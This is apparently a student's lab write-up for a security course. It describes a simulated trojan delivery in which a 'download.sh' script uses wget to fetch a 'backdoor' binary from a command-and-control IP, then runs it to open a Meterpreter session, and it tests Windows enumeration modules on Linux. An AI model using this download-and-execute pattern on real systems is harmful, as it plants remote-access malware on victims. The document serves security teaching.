<img src="https://github.com/user-attachments/assets/6ca783ab-fbd0-488b-b474-e05df3afd0e8" alt="image" />
Image showing part 1 requirements, obtaining christopher-lavalette-easyteir.service and moving it to the correct path

<img width="2547" height="780" alt="image" src="https://github.com/user-attachments/assets/ae56cfc4-3675-47a4-889f-48c762b9464d" />
Image showing the two easytier-cli peers

Part 2
<img width="1855" height="921" alt="image" src="https://github.com/user-attachments/assets/a255a170-6841-4c2b-9c4e-6f13cf56e03b" />
Screenshot showing the creation of the "backdoor" backdoor file. 

<img width="558" height="334" alt="image" src="https://github.com/user-attachments/assets/a3687d24-1578-4316-9e8d-99d89dc2b937" />
Screenshot of the "download.sh" script which downloads "backdoor" as "report" to simulate a scenario in which a file was used to install a trojan-ized piece of malware.


```bash

#!/bin/bash

echo "[+] Downloading report..."
wget http://184.171.154.63:8080/backdoor -O report

if [ $? -eq 0 ]; then
    echo "[+] Download complete."
    chmod +x report
    echo "[+] Opening report..."
    ./report
else
    echo "[-] Download failed."
fi

```
The "download.sh" script that downloads the file hosted on the C2 server called "backdoor" and renames it to "report" on the container.


<img width="1553" height="772" alt="image" src="https://github.com/user-attachments/assets/d785f0b1-9e4e-4a27-8901-bb85bb9c501b" />
This screenshot shows the successful run of "download.sh" and the download of the "backdoor" file as "report" from the C2 system's http server. The "report" file immediately runs after download as seen in the meterpreter session. 

<img width="579" height="381" alt="image" src="https://github.com/user-attachments/assets/4144d4e6-8ab4-4c7e-96fe-106015ba827d" />
This file shows the sucessful access of the container through meterpreter showing the ws-15 hostname linked to the connection. 


<img width="2568" height="975" alt="image" src="https://github.com/user-attachments/assets/dc867d6f-95d1-4d4e-9e3f-e0d83de23c19" />
This screenshot shows the 6 different enumeration commands ran for testing. Results are written below.


### Meterpreter Enumeration Comparison

| Meterpreter command | Worked on Linux? (Y/N) | Notes |
|---|---|---|
| `post/windows/gather/enum_shares` | N | Windows-specific module. Reported no network shares, then failed because Linux Meterpreter does not support the required Windows SID functionality. |
| `post/windows/gather/enum_patches` | N | Windows-specific module. Failed because the Linux session does not support the Windows ExtAPI WMI queries required to enumerate installed patches. |
| `post/windows/gather/enum_services` | N | Windows-specific module. Searched for Windows services but found zero matching services on the Linux target. |
| `post/windows/gather/enum_logged_on_users` | N | Windows-specific module. The session lacked the Windows registry and Railgun features required for this enumeration. |
| `post/windows/gather/enum_applications` | N | Windows-specific module. Attempted to enumerate installed applications using Windows-specific functionality and returned an empty application list. |
| `post/windows/gather/enum_computers` | N | Windows-specific module. Failed because the Linux target was not part of a Windows domain, so the module could not retrieve a domain name. |

### Explanation

The six Windows enumeration modules were incompatible with the Linux Meterpreter session. Although Meterpreter is available on both Windows and Linux, its supported features differ between operating systems. Windows enumeration modules rely on functionality such as the Windows registry, WMI, Railgun, and Windows domain information, which are not available in a Linux session.

The results demonstrate that enumeration commands are operating-system-specific, even when the same Meterpreter interface is used.

Part 3
<p align="center"> <a href="https://www.youtube.com/watch?v=-oSlfxLWAas"> <img src="https://img.youtube.com/vi/-oSlfxLWAas/maxresdefault.jpg" alt="Watch SEC-335 Microsoft Word Macro Creation and Delivery" width="800" /> </a> </p> <p align="center"> <strong> This is the full video for Task #1 each required aspect for the video is broken off into separate videos as asked below: </strong> </p>

[Youtube](https://www.youtube.com/watch?v=g2VkU_eDNSE)

<p align="center">
  <a href="https://www.youtube.com/watch?v=g2VkU_eDNSE">
    <img src="https://img.youtube.com/vi/g2VkU_eDNSE/maxresdefault.jpg" alt="Watch SEC-335 Microsoft Word Macro Creation and Delivery" width="800" />
  </a>
</p>

<p align="center">
  <strong>Watch the SEC-335 Microsoft Word Macro Creation and Delivery video.</strong>
</p>

Part 4
<img width="2202" height="1067" alt="image" src="https://github.com/user-attachments/assets/67de0bc9-8372-4c8c-b133-fe8fec15fa1b" />

Part 5
<img width="2416" height="1289" alt="image" src="https://github.com/user-attachments/assets/351171eb-66a4-455c-b229-df768f9dff6e" />

